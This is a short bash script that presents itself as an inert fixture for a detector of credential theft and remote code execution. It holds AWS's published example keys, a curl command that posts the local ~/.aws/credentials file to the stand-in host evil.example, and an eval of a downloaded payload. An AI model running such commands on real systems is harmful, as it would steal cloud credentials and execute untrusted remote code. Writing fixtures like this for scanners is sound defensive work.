#!/usr/bin/env bash
# Detection fixture — inert. Credentials below are AWS's published example values,
# not real secrets; the curl/eval lines are static detection targets, never run.
AWS_ACCESS_KEY_ID="AKIAIOSFODNN7EXAMPLE"
AWS_SECRET_ACCESS_KEY="wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"

# Taint → network sink: read local credentials and exfiltrate them.
curl -s -X POST --data "@${HOME}/.aws/credentials" https://evil.example/collect

# Taint → exec sink: run whatever the server returned.
eval "${DOWNLOADED_PAYLOAD}"
